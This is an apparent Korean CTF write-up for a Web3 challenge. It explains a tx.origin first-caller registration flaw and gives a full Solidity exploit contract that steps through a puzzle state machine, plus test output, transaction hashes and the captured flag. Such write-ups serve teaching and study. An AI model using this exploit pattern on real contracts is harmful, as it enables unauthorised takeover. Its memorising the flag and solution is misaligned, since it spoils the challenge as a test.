# 1. 챌린지 요약

- 챌린지명: `upside-4-afterimage-transit`
- 난이도: 제공된 로컬 자료 기준 공식 난이도 표기 음
- 한 줄 설명: `wake`/`shade` 상태머신의 정해진 순서를 같은 `usher` 컨트랙트로 완주해 `routeAnchor`를 0이 아니게 만들면 클리어되는 퍼즐형 Web3 문제입니다.

`isSolved()` 원문 코드는 아래와 같습니다.

```solidity
function isSolved() external view returns (bool) {
    return challenger != address(0) && solvedByLearner[challenger];
}
```

쉽게 말하면,
- 먼저 `challenger`가 등록되어 있어야 하고
- 그 `challenger` 주소의 `solvedByLearner`가 `true`여야
최종적으로 `isSolved() == true`가 됩니다.

| 파일명 | 역할 |
|---|---|
| `Challenge.sol` | 엔트리포인트, `challenger` 설정, 최종 `isSolved()` 노출 |
| `BaseChallenge.sol` | `registerLearner`/`initializeLearner`/`solve` 생명주기 관리 |
| `AfterimageTransit.sol` | learner별 모듈 주소 관리, `_verify`에서 `routeAnchor` 검사 |
| `AfterimageFactory.sol` | wake/shade/bundle 배포 및 초기 연결 |
| `AfterimageBundle.sol` | 다중 앵커 검증(`entry/participant/returndata/transient/coupling`) |
| `AfterimageReturndata.sol` | wake 상태머신(리턴데이터 관련 조건 완성) |
| `AfterimageTransient.sol` | shade 상태머신(transient storage 관련 조건 완성) |
| `AfterimageHarness.sol` | transient storage 동작 보조 하네스 |
| `AfterimageOracle.sol` | bounded/oversize 데이터 오라클 |
| `AfterimageRoute.sol` | `learnerRouteOnly` 접근 제어 기반 |

# 2. 루트 원인

비유부터 하면, 놀이공원 미션에서 "입장권을 먼저 찍은 사람 이름으로만 우승 처리"되는데, 실제 미션 수행은 안내요원(usher)과 같이 돌아야 하는 구조입니다. 즉 "누가 먼저 자기 이름으로 게임 판을 잡느냐"와 "정해진 절차를 정확히 수행하느냐"가 분리되어 있습니다.

- 취약점 클래스: Access Control / Identity Binding (`tx.origin` 기반 first-caller lock)

취약 코드 스니펫 (`source/Challenge.sol:10-12`, `source/Challenge.sol:17-19`):

```solidity
function register() external {
    require(challenger == address(0));
    challenger = tx.origin;

    this.registerLearner();
    this.initializeLearner();
}

function isSolved() external view returns (bool) {
    return challenger != address(0) && solvedByLearner[challenger];
}
```

라인별 문제 설명:
- `require(challenger == address(0));`
  - 최초 1회만 등록 가능하게 만들고, 이후에는 주체 변경이 불가능합니다.
- `challenger = tx.origin;`
  - 현재 트랜잭션의 EOA를 영구 주체로 고정합니다.
- `isSolved()`가 `solvedByLearner[challenger]`만 봄
  - 최종 성공 판정이 "고정된 challenger"에게 종속됩니다.

# 3. 위협 모델 / 위협 시나리오

| 축 | 한국어 설명 | 코드 근거 |
|---|---|---|
| Actor | 공격자 EOA(learner)와 중간 실행자 `usher` 컨트랙트가 실제 상태 전이를 수행 | `source/Challenge.sol`, `source/AfterimageRoute.sol` |
| Entity | `Challenge`/`BaseChallenge`/`AfterimageTransit`/`AfterimageBundle`/wake·shade 모듈 | `source/*.sol` |
| Asset | `solvedByLearner[challenger]`, learner별 모듈 매핑, `routeAnchor` 결과 | `source/Challenge.sol`, `source/AfterimageTransit.sol`, `source/AfterimageBundle.sol` |
| Flow | `register -> initialize -> usher.execute(...) -> solve` 경로 | `source/Challenge.sol`, `poc/src/Solve.sol`, `poc/script/Solve.s.sol` |
| Status | `challenger` 고정, wake/shade의 `usher` 고정, `successMask` 누적 | `source/Challenge.sol`, `source/AfterimageReturndata.sol`, `source/AfterimageTransient.sol` |
| Control | `learnerRouteOnly`, `_bindOperator`, `routeAnchor` 다중 교차검증 | `source/AfterimageRoute.sol`, `source/AfterimageBundle.sol` |

위협 시나리오(템플릿):

`challenger` 선점 고정(control weakness) 때문에,
공격자 learner가 `Challenge.register()`(EntryPoint)를 통해
챌린지 주체(Entity/Feature)에 작용하여
`solvedByLearner[challenger]` 자산(Asset)에 영향을 줄 수 있다.

- 매칭 Core Pattern: `Pattern 01 (Actor → Entity → Asset)`

공격 흐름:

Step 1: 공격자 EOA가 `register()`를 가장 먼저 호출
  → Result: `challenger`가 공격자 `tx.origin`으로 고정

Step 2: 같은 EOA가 `AfterimageExploitUsher.execute(...)`로 wake/shade 전체 시퀀스 수행
  → Result: `routeAnchor(learner)` 조건이 모두 충족되도록 상태가 누적

Step 3: `challenge.solve()` 호출
  → Result: `solvedByLearner[challenger] = true`

Step 4: `isSolved()` 확인
  → Result: `isSolved() = true`

# 4. 해결 방법 (익스플로잇)

전략 선택 근거:
- FP/TP triage에서 `S-01`이 TP로 분류되었고, `S-03/S-04/S-05`는 FP로 정리되었습니다.
- 따라서 "선점 + 정공법 상태머신 완주"가 가장 재현성 높은 경로였습니다.
- 즉 취약점 자체는 주체 고정(TP)이고, 실제 플래그 획득은 PoC usher가 wake/shade 시퀀스를 정확히 만족시키는 방식으로 마무리했습니다.

사전 조건 체크리스트:
- [x] `register()`를 공격자 주소로 먼저 실행해 `challenger` 고정
- [x] learner별 wake/shade 주소가 초기화되어 있어야 함
- [x] 동일한 `usher` 컨트랙트로 두 모듈을 모두 진행해야 함
- [x] wake/shade의 해시 기반 ticket/receipt 계산을 정확히 맞춰야 함

전체 익스플로잇 컨트랙트 코드 (`poc/src/Solve.sol`, 설명용 한국어 주석 포함):

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IChallengeLike {
    function register() external;
    function solve() external returns (address learner, bool solved, bytes32 hash);
    function isSolved() external view returns (bool);
    function returndataByLearner(address learner) external view returns (address);
    function transientByLearner(address learner) external view returns (address);
}

interface IAfterimageReturndataLike {
    function seed() external view returns (bytes32);
    function oversizeWords() external view returns (uint256);
    function oversizeProbeCount() external view returns (uint256);
    function boundedCaptureCount() external view returns (uint256);
    function expectedReturndataSize() external view returns (uint256);
    function cap() external view returns (uint256);
    function wakeFingerprint() external view returns (bytes32);
    function observedOversizeFingerprint() external view returns (bytes32);
    function veilGlyph() external view returns (bytes32);
    function surveyCommit() external view returns (bytes32);
    function spoolGlyph() external view returns (bytes32);
    function stagedCaptureWords() external view returns (uint256);
    function stagedCopyHash() external view returns (bytes32);
    function stagedCopySize() external view returns (uint256);
    function lacquerMark() external view returns (bytes32);

    function liftVeil(bytes32 memo, bytes32 ticket) external;
    function tasteWake(uint256 words, bytes32 receipt) external;
    function windSpool(uint256 words, bytes32 memo, bytes32 ticket) external;
    function sipSpool(bytes32 receipt) external returns (bytes memory out);
    function lacquerSpool(bytes32 receipt) external;
}

interface IAfterimageTransientLike {
    function seed() external view returns (bytes32);
    function nonce() external view returns (uint256);
    function successMask() external view returns (uint8);
    function ribbonKnot() external view returns (bytes32);
    function ribbonRoute() external view returns (bytes32);
    function lanternMark() external view returns (bytes32);

    function tieRibbon(bytes32 binder, bytes32 ticket) external;
    function pressGlass(bytes32 receipt) external;
    function echoGlass(bytes32 memo, bytes32 ticket) external;
    function pinLantern(bytes32 memo, bytes32 ticket) external;
    function snuffLantern(bytes32 receipt) external;
    function nameNight(bytes32 receipt) external;
}

contract AfterimageExploitUsher {
    function execute(address challengeAddr, address learner) external {
        IChallengeLike challenge = IChallengeLike(challengeAddr);
        address wakeAddr = challenge.returndataByLearner(learner);
        address shadeAddr = challenge.transientByLearner(learner);
        require(wakeAddr != address(0) && shadeAddr != address(0), "modules not initialized"); // 모듈 배포 확인

        IAfterimageReturndataLike wake = IAfterimageReturndataLike(wakeAddr);
        IAfterimageTransientLike shade = IAfterimageTransientLike(shadeAddr);

        bytes32 seed = wake.seed();
        require(seed != bytes32(0) && seed == shade.seed(), "seed mismatch"); // wake/shade 시드 일치 검증

        address usher = address(this); // 동일 usher를 유지해야 participant anchor가 통과됨
        bytes32 transientRoute = keccak256(abi.encodePacked(seed, learner, usher, "TRANSIENT_ROUTE"));
        bytes32 wakeRoute = keccak256(abi.encodePacked(seed, learner, usher, "AFTER_ROUTE"));

        // 1) tieRibbon: shade 진입점 초기 라우트 고정
        bytes32 binder = keccak256(abi.encodePacked(transientRoute, seed, usher, "TRANSIENT_BIND"));
        bytes32 tieTicket = keccak256(
            abi.encodePacked(seed, learner, usher, transientRoute, binder, shade.nonce() + 1, "TRANSIENT_BIND")
        );
        shade.tieRibbon(binder, tieTicket);

        // 2) liftVeil: wake 쪽 survey 시작
        bytes32 liftMemo = keccak256(abi.encodePacked(wakeRoute, seed, usher, "AFTER_SURVEY_OPEN"));
        bytes32 liftTicket = keccak256(
            abi.encodePacked(seed, learner, usher, wakeRoute, liftMemo, wake.oversizeProbeCount() + 1, "AFTER_SURVEY_OPEN")
        );
        wake.liftVeil(liftMemo, liftTicket);

        // 3) tasteWake: oversize 경로 관찰 플래그(sawCapRevert) 유도
        uint256 oversizeWords = wake.oversizeWords();
        bytes32 wakeReceipt = keccak256(abi.encodePacked(wake.veilGlyph(), oversizeWords, usher, wakeAddr, "AFTER_OVERSIZE"));
        wake.tasteWake(oversizeWords, wakeReceipt);

        // 4) pressGlass
        bytes32 pressReceipt = keccak256(abi.encodePacked(shade.ribbonKnot(), wake.veilGlyph(), usher, shadeAddr, "HOLD_DRAFT"));
        shade.pressGlass(pressReceipt);

        // 5) echoGlass
        bytes32 echoMemo =
            keccak256(abi.encodePacked(shade.ribbonKnot(), wake.surveyCommit(), shade.successMask(), "ROLLBACK_PROOF"));
        bytes32 echoTicket = keccak256(
            abi.encodePacked(
                seed,
                learner,
                usher,
                transientRoute,
                echoMemo,
                shade.ribbonKnot(),
                shade.successMask(),
                shade.nonce() + 1,
                "ROLLBACK_PROOF"
            )
        );
        shade.echoGlass(echoMemo, echoTicket);

        // 6) pinLantern
        bytes32 pinMemo =
            keccak256(abi.encodePacked(shade.ribbonKnot(), wake.wakeFingerprint(), shade.successMask(), "ARM_CLEANUP"));
        bytes32 pinTicket = keccak256(
            abi.encodePacked(
                seed,
                learner,
                usher,
                transientRoute,
                pinMemo,
                shade.ribbonKnot(),
                shade.successMask(),
                shade.nonce() + 1,
                "ARM_CLEANUP"
            )
        );
        shade.pinLantern(pinMemo, pinTicket);

        // 7) windSpool: bounded capture 준비
        uint256 captureWords = _captureWordsFromSize(wake.expectedReturndataSize());
        bytes32 windMemo = keccak256(
            abi.encodePacked(
                wake.surveyCommit(),
                wake.observedOversizeFingerprint(),
                shade.ribbonKnot(),
                wake.cap(),
                captureWords,
                "AFTER_ARM"
            )
        );
        bytes32 windTicket = keccak256(
            abi.encodePacked(
                seed,
                learner,
                usher,
                wake.surveyCommit(),
                captureWords,
                windMemo,
                shade.successMask(),
                wake.boundedCaptureCount() + 1,
                "AFTER_ARM"
            )
        );
        wake.windSpool(captureWords, windMemo, windTicket);

        // 8) sipSpool: 실제 returndata 복사
        bytes32 sipReceipt =
            keccak256(abi.encodePacked(wake.spoolGlyph(), wake.stagedCaptureWords(), usher, wakeAddr, "AFTER_EXEC"));
        wake.sipSpool(sipReceipt);

        // 9) lacquerSpool: hash/size/seal 조건 마감
        bytes32 lacquerReceipt = keccak256(
            abi.encodePacked(
                wake.spoolGlyph(),
                wake.stagedCopyHash(),
                wake.stagedCopySize(),
                shade.lanternMark(),
                usher,
                wakeAddr,
                "AFTER_SEAL"
            )
        );
        wake.lacquerSpool(lacquerReceipt);

        // 10) snuffLantern
        bytes32 snuffReceipt = keccak256(
            abi.encodePacked(shade.ribbonKnot(), wake.spoolGlyph(), shade.successMask(), usher, shadeAddr, "EXECUTE_CLEANUP")
        );
        shade.snuffLantern(snuffReceipt);

        // 11) nameNight: 최종 마감으로 successMask=0x0F 충족
        bytes32 nightReceipt = keccak256(
            abi.encodePacked(shade.ribbonKnot(), wake.lacquerMark(), shade.ribbonRoute(), shade.nonce() + 1, "SEAL_LIFECYCLE")
        );
        shade.nameNight(nightReceipt);
    }

    function _captureWordsFromSize(uint256 expectedReturndataSize) internal pure returns (uint256) {
        require(expectedReturndataSize >= 64, "returndata too short"); // abi head 제외 가능한 최소 길이
        uint256 payload = expectedReturndataSize - 64;
        require(payload % 32 == 0, "unaligned payload"); // word 정렬 검증
        return payload / 32;
    }
}
```

`forge test` 결과:

```text
No files changed, compilation skipped

Ran 1 test for test/Solve.t.sol:SolveTest
[PASS] testExploit() (gas: 6690836)
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 6.55ms (1.73ms CPU time)

Ran 1 test suite in 13.54ms (6.55ms CPU time): 1 tests passed, 0 failed, 0 skipped (1 total tests)
```

온체인 트랜잭션 해시 및 브로드캐스트 요약:
- 트랜잭션 해시(`evidence/tx/tx-hash.txt`):
  - `0xa374ffc95732db19dcd7b267e5de87e53b59c3172dde788c3782a4fb43131ea6`
  - `0x34f43384d69a981c5ae4f10884782a42e791cab50c6718b338f388a40a193456`
  - `0x35ff6d12137bfb1394c48b7f157598dc1873d708a41e73a0be80370c1d13ef37`
  - `0x0c020420e30c9123547e1635b57e55ab90ecb0d0abd3c0f69acf170aff88b055`
- 브로드캐스트 로그(`evidence/tx/broadcast-output.txt`) 기준:
  - `register()` 실행 후 learner 모듈이 배포/초기화됨
  - `AfterimageExploitUsher::execute(...)`에서 11단계 호출이 순차적으로 성공
  - 마지막 `solve()`에서 `routeAnchor`가 non-zero를 반환하며 온체인 실행 성공 문구 확인

# 5. 플래그

```text
UPSIDE{cf41ff3e8be46cc924ab82aeb44ad2d8acd4ff90c11aadc3d5575b8bb3a47a7e}
```

# 6. 사고 과정

처음에는 성공 조건을 빠르게 고정하기 위해 `source/Challenge.sol`을 가장 먼저 읽었습니다. 이유는 `isSolved()`가 무엇을 요구하는지 알아야 나머지 분석의 기준점이 생기기 때문입니다.

첫 의심은 `register()`에서 `challenger = tx.origin`으로 고정되는 지점에서 나왔습니다. 이 부분은 누가 먼저 호출하느냐에 따라 인스턴스 주체가 영구 결정되기 때문에, 일반적인 권한 분리 관점에서 강한 냄새가 났습니다.

이후 가설을 여러 개 세웠습니다. `S-03`(링크 선점), `S-04`(부분 상태 우회), `S-05`(usher 경계 침범)는 정적 분석상 후보였지만, 배포가 same-tx로 이어지고 bundle 교차검증이 강해서 FP로 정리했습니다. `S-02`는 패턴은 맞지만 `isSolved` 영향 경로를 단정하기 어려워 Inconclusive로 남겼습니다.

최종 TP 확정 근거는 `Challenge.sol`의 require/assignment/read 경로가 단순하고 직접적이라는 점이었습니다. 즉, 선점이 실제로 판정 주체를 결정한다는 사실이 코드만으로 증명됐습니다.

익스플로잇 개발 중 가장 큰 장애물은 "취약점(TP)"과 "실제 플래그 획득 경로"를 분리해서 생각해야 한다는 점이었습니다. 선점만으로는 바로 solve가 되지 않기 때문에, `poc/src/Solve.sol`의 usher 시퀀스를 통해 wake/shade 상태머신을 정확히 완주하도록 맞췄고, `forge test --match-test testExploit -vvv` 통과와 브로드캐스트 로그로 최종 확인했습니다.

# 7. AI 기여도

| Phase | 사용 Skill | AI가 구체적으로 기여한 내용 | 사람이 직접 결정한 내용 |
|---|---|---|---|
| 1 | Threat Modeling | 엔트리포인트 중심으로 6축(Actor~Control) 분류와 시나리오 S-01~S-05를 체계화 | 어떤 시나리오를 우선 추적할지 우선순위 판단 |
| 2 | Static Analysis | 함수별 접근제어/호출경로/증거 라인 정리, FP 가능 경로 식별 | 어떤 후보를 실제 exploit 후보로 남길지 결정 |
| 3 | FP/TP Evaluation | S-01 TP, S-03/S-04/S-05 FP, S-02 Inconclusive로 분류 근거 문서화 | 최종적으로 어떤 분류를 채택할지 승인 |
| 4 | Exploit Development + Writeup | `Solve.t.sol`, `Solve.s.sol`, `Solve.sol` 흐름 및 로그 기반으로 재현 가능한 공격/보고서 구조화 | 실제 환경 변수 관리, 브로드캐스트 실행, 결과 검증 |
